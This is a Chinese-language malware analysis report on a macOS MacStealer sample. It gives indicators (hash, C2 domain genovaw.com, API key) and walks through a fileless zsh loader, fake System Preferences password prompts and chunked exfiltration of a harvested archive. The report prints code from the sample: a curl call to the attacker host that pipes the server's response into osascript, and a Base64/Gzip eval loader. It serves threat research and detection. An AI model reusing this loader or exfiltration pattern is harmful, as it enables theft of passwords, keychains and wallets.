# [sample] MacStealer（genovaw[.]com / 2a3a49a0）无文件 zsh 加载器与同源 MaaS 动态窃密样本剖析

* **攻击类型**：密码框诱导（`macOS` 无文件 `zsh` 加载器 + 远端动态 `osascript` 假系统设置密码弹窗窃密）
* **活跃时间与地区**：2026 年 9 月 20 日首次发现（分析归档于 2026 年 12 月 6 日）· 面向全球 `macOS` 桌面端用户（原始样本档案未披露具体受害国家、感染数量与涉案金额）
* **涉事软件与样本**：
  * **恶意家族**：`MacStealer`（底层模板与 `MacSync` 同源）
  * **投递载体与文件名**：`genovaw_loader.sh`（`#!/bin/zsh` Base64+Gzip Here-Doc 脚本，标签 `PAYLOAD_m22914554612161`，体积 `1,470` 字节）
  * **代码签名**：无签名纯文本脚本
  * **C2 与远程端点**：`http://genovaw.com/dynamic?txd=001e07c934e19b9d10f621c6b7546b43b2fb1c7b8fce2625fc7b767dfb626336`、`http://genovaw.com/dynamic?txd=...&pwd=$1`、`http://genovaw.com/gate?buildtxd=...&upload_id=...&chunk_index=...&total_chunks=...`
  * **硬编码认证凭据**：`api-key: 537555d1ec1023dc143987716578bac520b43b035d22444f79c910a6ad6099cc`
  * **本地暂存产物**：`/tmp/osalogging.zip`
  * **SHA-256 哈希**：`2a3a49a04d3addb433bd56181f1b95b94a2467926790059ddb3669860c76ce93`
  * **本地样本总库路径**：`样本总库_All_Samples/02_密码框诱导_Credential_Phishing/macOS/malicious_samples/raw_archives/MacStealer_2a3a49a04d3a_2a3a49a04d3addb433bd56181f1b95b94a2467926790059ddb3669860c76ce93.zip`、`样本总库_All_Samples/02_密码框诱导_Credential_Phishing/macOS/malicious_samples/payloads/MacStealer_2a3a49a04d3addb4.sh`

---

### 攻击链路完整还原（按阶段融合：行为序列 × 真实诱骗原话 × 对应实景截图）

#### 阶段 1：接触引流与终端命令行投递诱导

* **行为序列与强迫交互**：
  1. 攻击者通过仿冒页面或终端修复引导，诱骗受害者访问 `genovaw[.]com` 关联诱饵链路，复制单行 `zsh` 安装/修复命令并在本地终端粘贴执行，或直接运行 `genovaw_loader.sh`（首行声明 `#!/bin/zsh`）。
  2. 外层脚本体量仅 `1,470` 字节，将第二阶段逻辑以 `Base64 + Gzip` 压缩后嵌入 `PAYLOAD_m22914554612161` Here-Doc 代码块中（密文以 Gzip 魔数编码 `H4sIA...` 起始）。
  3. 受害者触发脚本后，系统先执行 `base64 -D | gunzip` 内存解压并通过 `eval "$d24196"` 直接求值运行，全程不产生明文二阶段脚本落盘文件。
* **真实诱骗原话 / 界面文案**：

> **【原文转述话术】**
> * 诱饵页面面向开发或终端故障排查场景，以「安装组件 / 修复配置」名义诱导用户在 Terminal 粘贴执行命令行，并在执行前或执行后要求输入本机开机密码以完成授权。

![阶段 1 实景（同家族/同序列参考）：面向终端场景的命令行安装与密码确认引导页，深色终端窗口上叠黄色警告弹窗与三步粘贴命令说明](../../../../assets/samples/macos/ref_lab_jamf_dev_terminal_installer.png)

#### 阶段 2：静默后台守护化与远端动态载荷管道拉取

* **行为序列与强迫交互**：
  1. 解码后执行的 `daemon_function()` 首先将标准输入、标准输出与标准错误全部重定向至 `/dev/null`（`exec </dev/null`、`exec >/dev/null`、`exec 2>/dev/null`），并以 `&` 放到后台运行后立即让前台父进程 `exit 0` 退出，使终端快速恢复提示符以降低受害者警觉。
  2. 后台守护进程伪装 Safari/Chrome 常见 `User-Agent` 并在请求头携带 `api-key`，向 `http://genovaw.com/dynamic?txd=001e07c934e19b9d10f621c6b7546b43b2fb1c7b8fce2625fc7b767dfb626336` 发起 HTTP 请求。
  3. 若调用时已带入命令行参数 `$1`（密码参数），则改向 `http://genovaw.com/dynamic?txd=...&pwd=$1` 请求服务端下发下一阶段脚本，并直接通过管道 `| osascript` 送入系统 AppleScript 解释器执行。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体界面文案（该阶段为纯后台无界面网络管道拉取）。

#### 阶段 3：假系统设置模态密码框弹出与开机口令窃取

* **行为序列与强迫交互**：
  1. 结合同源 `MacSync / MacStealer` 动态 `/dynamic` 管道行为机制，远端下发至 `osascript` 的脚本在展示任何正常应用界面之前，先行拉起仿冒 `System Preferences` 的原生系统模态密码框，借系统变更或应用授权名义索取用户 macOS 登录口令。
  2. 密码框采用密文掩码输入（`with hidden answer`），在同家族交互中若用户尝试点击取消、留空或输入错误口令，则持续重弹施压，直至获取有效开机密码（具体远端下发弹窗的逐字文案需依赖服务端在野存活时的动态响应）。
* **真实诱骗原话 / 界面文案**：

> **【原文转述话术】**
> * 远端 `osascript` 弹窗伪装成 `System Preferences` / `macOS` 系统配置要求，以「需要输入您的登录密码以允许更改并继续完成配置」的话术诱导用户提交开机口令。

![阶段 3 实景（同家族/同序列参考）：前置模态索密弹窗，灰色窗口配橙色挂锁图标并提示 System Preferences wants to make changes. Type your password to allow this.](../../../../assets/samples/macos/ref_lab_jamf_syspref_single_ok_pwd.png)

#### 阶段 4：钥匙串与浏览器凭据打包、分片外传与伪报错退场

* **行为序列与强迫交互**：
  1. 窃密阶段利用已获取的用户口令解锁钥匙串并收割浏览器凭据、敏感配置及钱包数据，将采集产物统一归档打包至本地 `/tmp/osalogging.zip`。
  2. 脚本中的分片上传器检测 `/tmp/osalogging.zip` 非空后，将其按 `10 MB`（`10 * 1024 * 1024` 字节）切块，利用 `dd` 逐片读取并通过 `curl -X PUT --data-binary @-` 向 `http://genovaw.com/gate?buildtxd=...&upload_id=...&chunk_index=...&total_chunks=...` 上传，单个分片最多重试 8 次（退避休眠 `3 + attempt * 2` 秒）。
  3. 全部数据上传完成后执行 `rm -f "/tmp/osalogging.zip"` 清理暂存归档；在同序列攻击链末尾，攻击者常弹窗伪造「应用已损坏 / 建议推出磁盘映像」报错掩护退场。
* **真实诱骗原话 / 界面文案**：原文未披露本样本服务端动态下发阶段的尾窗逐字文案（下图为同序列 DMG 载体常见的退场掩护弹窗实景参考）。

![阶段 4 实景（同家族/同序列参考）：窃密完成后常见的伪损坏警告弹窗，提示软件已损坏且无法打开、建议推出磁盘映像（Eject Disk Image）以掩护退场](../../../../assets/samples/macos/ref_lab_objsee_fake_damaged_alert.png)

---

### 真实样本静态逆向与代码对抗特征

1. **外层 Base64 + Gzip Here-Doc 无文件加载器（实测 `1,470` 字节源码）**：
   ```zsh
   #!/bin/zsh
   d24196=$(base64 -D <<'PAYLOAD_m22914554612161' | gunzip
   H4sIANR8pWoAA91WbW/bNhD+7l9xdRXDasDoxZZkJ1HTYAvQoEg7JA0WrCsMiqJsIrKkWXTjpO1/
   ...
   PAYLOAD_m22914554612161
   )
   eval "$d24196"
   ```
   外层采用随机编号 Here-Doc 标签规避静态关键字匹配，仅在内存中通过 `eval` 解开核心载荷。

2. **静态解压后的同源 `daemon_function()` 与 `10 MB` 分片外传器**：
   ```zsh
   local domain="genovaw.com"
   local token="001e07c934e19b9d10f621c6b7546b43b2fb1c7b8fce2625fc7b767dfb626336"
   local api_key="537555d1ec1023dc143987716578bac520b43b035d22444f79c910a6ad6099cc"
   local file="/tmp/osalogging.zip"
   if [ $# -gt 0 ]; then
       curl -k -s --max-time 30 \
           -H "User-Agent: Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36" \
           -H "api-key: $api_key" \
           "http://$domain/dynamic?txd=$token&pwd=$1" | osascript
   else
       curl -k -s --max-time 30 \
           -H "User-Agent: Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36" \
           -H "api-key: $api_key" \
           "http://$domain/dynamic?txd=$token" | osascript
   fi
   ```
   经逐行比对，其 `daemon_function()` 重定向逻辑、`/dynamic?txd=...&pwd=$1` 管道喂入 `osascript`、`/tmp/osalogging.zip` 路径以及基于 `dd` 的 `10 MB` 分片 `PUT /gate` 协议与同期 `MacSync` 样本完全一致，实证两者共享同一套底层 MaaS 投递基础设施。

---

### 来源清单（权威网页 + 真实样本归档）

* **权威网页报告**：
  * 无外部独立网页报告（本篇依据在野捕获实样静态解码与既有案例档案整理，背景关联同目录下 `[事件] MacStealer借DMG载体弹出假System Preferences密码框窃取钥匙串回传Telegram.md`）。
* **真实下载样本**：
  * SHA-256：`2a3a49a04d3addb433bd56181f1b95b94a2467926790059ddb3669860c76ce93`
  * 本地样本总库路径：`样本总库_All_Samples/02_密码框诱导_Credential_Phishing/macOS/malicious_samples/raw_archives/MacStealer_2a3a49a04d3a_2a3a49a04d3addb433bd56181f1b95b94a2467926790059ddb3669860c76ce93.zip`
  * 本地解包载荷路径：`样本总库_All_Samples/02_密码框诱导_Credential_Phishing/macOS/malicious_samples/payloads/MacStealer_2a3a49a04d3addb4.sh`
